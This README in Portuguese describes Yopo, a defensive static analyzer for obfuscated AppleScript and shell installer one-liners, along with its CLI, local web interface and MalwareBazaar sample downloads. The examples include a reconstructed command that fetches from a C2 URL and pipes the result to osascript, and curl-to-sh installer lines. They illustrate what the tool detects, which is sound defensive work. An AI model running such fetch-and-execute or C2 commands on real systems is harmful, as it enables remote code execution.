# Yopo

Yopo é um analisador defensivo e local para AppleScript/`osascript` ofuscado.
A análise não executa amostras, subprocessos ou automações macOS. O analisador de AppleScript funciona offline. A inspeção opcional de instaladores
e as consultas ao MalwareBazaar podem acessar a rede.

## Por que Yopo?

Yopo é o nome de um preparado feito com sementes da árvore *Anadenanthera peregrina*. Alguns povos indígenas da bacia do Orinoco o utilizam em [rituais ligados a experiências visionárias](https://pubmed.ncbi.nlm.nih.gov/17610173/). A ideia de enxergar além da primeira impressão inspirou o nome do projeto, que também forma o acrônimo *You Outfox Pesky Obfuscators*.

O ícone do app para macOS veio de outra inspiração, o filtro dos sonhos. No nosso desenho, fios se cruzam e viram trilhas de circuito. Foi daí que surgiu **Codecatcher**. Antes de colar um comando no Terminal, você pode colocá-lo nessa trama e ver o que ele esconde. Letras soltas e números, por exemplo, podem formar uma instrução para baixar um arquivo.

*See through the illusion. Catch the code.*

## Conferir um comando antes de colar no Terminal

[Baixar o Yopo 0.3.0 para macOS com Apple Silicon](https://github.com/fcavallari/yopo/releases/tag/v0.3.0).
O aplicativo tem assinatura local e ainda não passou pela notarização da Apple.

O [Yopo experimental em Rust para macOS](rust/yopo/README.md) abre uma janela
para análise local ou lê o clipboard uma única vez com `--clipboard`.
O binário é independente do CLI TypeScript. A versão publicada 0.3.0 oferece apenas leitura sob demanda.

No app 0.4.0 compilado a partir do código, o [Clipboard Monitor](rust/yopo/README.md#clipboard-monitor) é opcional e começa desligado. No macOS 15.4 ou posterior, use **Yopo → Clipboard Monitor → Start monitoring…** para iniciar uma sessão. Fechar a janela mantém a sessão na barra de menus. Para encerrá-la, escolha **Stop monitoring** ou **Quit Yopo**. O monitor não bloqueia colagens. Ele pode ler texto sensível e o aviso pode chegar depois da colagem.

A análise inicial é offline. A prévia decodificada é opcional e a inspeção
HTTPS de um script exige App Sandbox e confirmação explícita do destino.

## Uso

```sh
npm install
npm run build
npm exec --workspace @yopo/cli -- yopo analyze fixtures/obfuscated-shell.applescript --format json
```

Use `--format markdown` para um relatório legível e `--output report.json`
para salvar a saída. O Markdown mostra quando a análise é parcial e lista
os diagnósticos. Conteúdo decodificado continua não confiável.

Scripts compilados `.scpt` e `.scptd` não são suportados nesta versão.
O motor reconstrói expressões literais e grupos entre parênteses com
`character id`, `ASCII character`, `string id` e concatenação. Em comandos
mistos, ele mostra os trechos estáticos e preserva as partes dinâmicas;
valores comprovados por atribuições simples também aparecem no comando.
Um diagnóstico indica quando o argumento de `do shell script` segue
desconhecido, mesmo sem ofuscação detectada. Quando o argumento inteiro é literal, ele é
reconstruído como um comando contínuo para a detecção de comportamento.
Os spans das transformações apontam para o texto original.

O motor também resolve `item N of` para listas AppleScript completas em uma
única linha, quando todos os elementos são expressões escalares determinísticas
que ele já consegue avaliar. Por exemplo:

```applescript
set cmds to {"echo ok", "curl https://example.invalid/a"}
do shell script item 2 of cmds
```

O índice é constante e começa em 1; índices negativos contam do fim da lista
(`item -1 of cmds` seleciona o último elemento). Também é aceita uma lista
literal completa diretamente após `of`. Índice zero, fora do intervalo,
fracionário ou dinâmico não é resolvido. Listas malformadas, aninhadas,
multilinha ou com algum elemento desconhecido não recebem um valor presumido.
Após mutação, cópia, alias ou fluxo de controle que impeça provar o valor, a
referência permanece no código reconstruído. A análise tem limites de tamanho,
quantidade de listas e profundidade de expansão.

Para uma lista estática imediatamente antes de um `repeat with`, o Yopo pode
mostrar cada elemento como **comando possível** quando o corpo do loop passa
pela verificação conservadora e usa o elemento diretamente em `do shell script`.
Por exemplo:

```applescript
set cmds to {"id", "whoami"}
repeat with c in cmds
  do shell script c
end repeat
```

O relatório JSON (`schemaVersion: "1.3"`) inclui `commandCandidates` separado
de transformações, achados e indicadores. Cada entrada tem `status: "possible"`,
`execution: "unknown"`, o valor e os spans da definição, do loop e do argumento
de shell. Isso não comprova que algum comando tenha sido executado. O argumento
continua sem resolução no código reconstruído, e o diagnóstico de análise
parcial permanece. O Markdown mostra a linha, a coluna e um trecho limitado do
elemento original; a interface web permite selecionar exatamente esse elemento
no código de entrada. Se a lista ou o corpo do loop não puderem ser comprovados,
`commandCandidates` fica vazio.

O JSON também inclui `targetManifests`: linhas de pares rótulo/caminho
observadas no código original, na ordem em que foram acrescentadas a um
acumulador. Cada manifesto tem `status: "observed"` e `execution: "unknown"`;
isso não comprova que as linhas foram usadas em tempo de execução. Cada campo
tem expressão e span originais, além de um estado independente: `proven` traz
um valor estático; `symbolic` preserva a expressão dinâmica e trechos estáticos
comprovados; `unknown` preserva apenas a expressão. Um caminho simbólico ou
desconhecido não é um indicador completo. `interrupted: true` significa que o
relatório contém somente o prefixo observado antes de uma barreira, com um
diagnóstico de análise parcial. O Markdown mostra estados, linha e coluna;
a interface web oferece botões para selecionar cada campo exato na origem.

O JSON também inclui `shellSinks`: uma entrada por `do shell script`, em ordem
de origem, com o span do argumento e o comando renderizado em uma linha. O que
o Yopo não consegue provar aparece como `⟨expressão⟩`. Por exemplo:

```text
nohup sh -c 'curl -X POST '⟨c2Url⟩' -d 'txid=1d64…&smodule' | osascript' > /dev/null 2>&1 &
```

Cada entrada tem `status` (`proven`, `symbolic` ou `unknown`),
`execution: "unknown"`, `parts` (trechos `text` e `dynamic`, que desambiguam
um `<` do shell de um marcador) e `truncated`. A propagação é conservadora:

- valores parcialmente dinâmicos propagam em trecho reto de código;
- a única atribuição de uma variável, feita fora de qualquer bloco, vale para
  o resto do mesmo handler;
- uma `property` com valor literal que nunca é reatribuída vira constante.

Quando o valor de `quoted form of` é parcialmente dinâmico, ele aparece entre
aspas simples sem reescapar: é uma forma de leitura, não um comando pronto
para executar. O Markdown mostra a lista antes do código reconstruído; na
interface web, o número da linha seleciona o argumento na origem.

As regras de comportamento também rodam sobre cada comando renderizado. Esses
achados têm `sourceKind: "shell-sink"`, o `span` do argumento do
`do shell script` e o trecho do comando como evidência. A regra
`shell-execution` não roda nesse caso, porque repetiria cada comando.

No JSON, `findings` e `indicators` trazem todas as ocorrências. O Markdown e a
interface web agrupam: um item por regra, do mais grave para o menos grave, e
um item por indicador (tipo e valor), com as linhas onde ele aparece.

- **Markdown:** dentro de cada regra, uma linha por evidência, com as origens
  e os números de linha. Repetições exatas aparecem uma vez só.
- **Web:** cada lugar aparece uma vez, com as origens que o encontraram (por
  exemplo, "Original e comando shell · linha 3").

Achados e indicadores extraídos do texto reconstruído são **evidência lexical**:
mostram texto presente na reconstrução, não comprovam que um comando será
executado. Se parte do argumento de `do shell script` continuar dinâmica, o
CLI e a interface web marcam a análise como parcial e preservam essa parte.

## Interface web local

```sh
npm exec --workspace @yopo/cli -- yopo web
```

Abra o endereço mostrado pelo comando (por padrão, `http://127.0.0.1:8787`).
Use `--port 9000` para outra porta. Cole um script ou abra um arquivo de texto
AppleScript. A página usa o mesmo motor de análise do CLI, escuta apenas em
`127.0.0.1` e não executa o código enviado. O relatório mostra diagnósticos
de análise parcial e a origem de cada achado ou indicador, com número de linha.

## Inspecionar um instalador

Execute `npm run build` e `npm exec --workspace @yopo/cli -- yopo web`. Abra
**Inspecionar instalador** na página inicial. Cole uma linha simples como
`curl -fsSL https://exemplo.invalid/install.sh | sh` para ver sua explicação. O formato
`/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"`
também é reconhecido. A inspeção lê o conteúdo sem invocar o Bash.
O domínio de exemplo serve apenas para demonstrar a leitura local. Para
inspecionar conteúdo, use a URL pública do projeto desejado.

1. Clique em **Inspecionar script** para baixar uma cópia. Confira os efeitos
   e as linhas de origem. O suporte cobre um subconjunto de shell e sinaliza
   trechos indeterminados.
2. Quando houver opções, selecione a plataforma de destino. Confira a URL
   antes de clicar em **Inspecionar este arquivo também**. Quando necessário,
   consulte a versão textual primeiro.
3. Para ELF e Mach-O, confira arquitetura, SHA-256, referência de integridade
   disponível e contexto de execução. Abra o trecho do instalador para
   conferir os privilégios. **Salvar cópia inspecionada** entrega os mesmos
   bytes que produziram o hash.
4. A consulta opcional ao MalwareBazaar usa a chave do servidor. Sem chave,
   copie o hash para a busca manual. O VirusTotal pode ser consultado pelo
   navegador. O envio de uma amostra é manual e pode compartilhá-la com
   terceiros. Um hash desconhecido deixa a reputação em aberto.

Os downloads se limitam a HTTP(S) público, até 32 MiB por arquivo. A leitura
de scripts e manifestos cobre até 256 KiB de texto UTF-8. As cópias ficam em
memória por até 15 minutos ou até o encerramento do servidor. O Yopo faz
análise estática. A presença de uma assinatura, por si só, mantém a autoria
sem confirmação.

O campo também reconhece pipes de curl para bash. Um comando escrito como
argumento literal de echo aparece como texto. Quando Base64 literal alimenta
um shell, a página exibe a decodificação para revisão local.

Para PowerShell (inclusive pwsh), cmd.exe e mshta.exe, a inspeção identifica
o programa inicial e preserva os argumentos visíveis. A interface indica o
modo reconhecido ou marca os argumentos como indeterminados. Essa leitura
parcial funciona offline.

Para o instalador do rustup, selecione **macOS · Apple Silicon**. O relatório
mostra o download previsto em ambiente padrão e as linhas que contribuíram
para a URL. O motor interpreta funções e variáveis sem chamar o shell.
Funções auxiliares do rustup que dependem do sistema têm comportamento
modelado para o conjunto de definições revisado. Uma mudança nessas funções
pode deixar o destino indeterminado até nova revisão.

## MalwareBazaar

Configure a variável de ambiente `MALWAREBAZAAR_API_KEY` com sua chave de API.
Depois consulte um hash SHA-256:

```sh
npm exec --workspace @yopo/cli -- yopo bazaar info <sha256>
```

Para baixar o ZIP protegido por senha, escolha explicitamente um diretório de
quarentena já existente, fora do repositório:

```sh
mkdir -m 700 /tmp/yopo-quarantine
npm exec --workspace @yopo/cli -- yopo bazaar fetch <sha256> --dir /tmp/yopo-quarantine
```

O Yopo valida a estrutura do ZIP e seus indicadores de criptografia AES-128,
depois salva `<sha256>.zip` com permissão `0600`, sem extrair nem sobrescrever
arquivos. Ele não verifica o conteúdo criptografado. A resposta informa também
o SHA-256 do **arquivo ZIP**; ele é diferente
do hash da amostra contida nele. Downloads podem conter malware real: mantenha
os arquivos em ambiente controlado. A API do MalwareBazaar exige `Auth-Key` e
aplica limites de uso e download.

## GitHub Pages

A versão estática executa a análise inteiramente no navegador, sem enviar o
script a uma API. Ela oferece a mesma interface de análise; o CLI e a integração
com MalwareBazaar continuam disponíveis apenas na instalação local.

Para gerar os arquivos estáticos:

```sh
npm install
npm run build:site
```

O resultado fica em `site-dist/`. Para publicar, em **Settings → Pages** do
repositório, escolha **GitHub Actions** como fonte. O workflow publica após
cada push para `main` e também pode ser executado manualmente na aba Actions.
Se a branch principal tiver outro nome, ajuste o gatilho em
`.github/workflows/static.yml`. A página usa caminhos relativos e funciona
no endereço de projeto `https://<usuario>.github.io/<repositorio>/`.
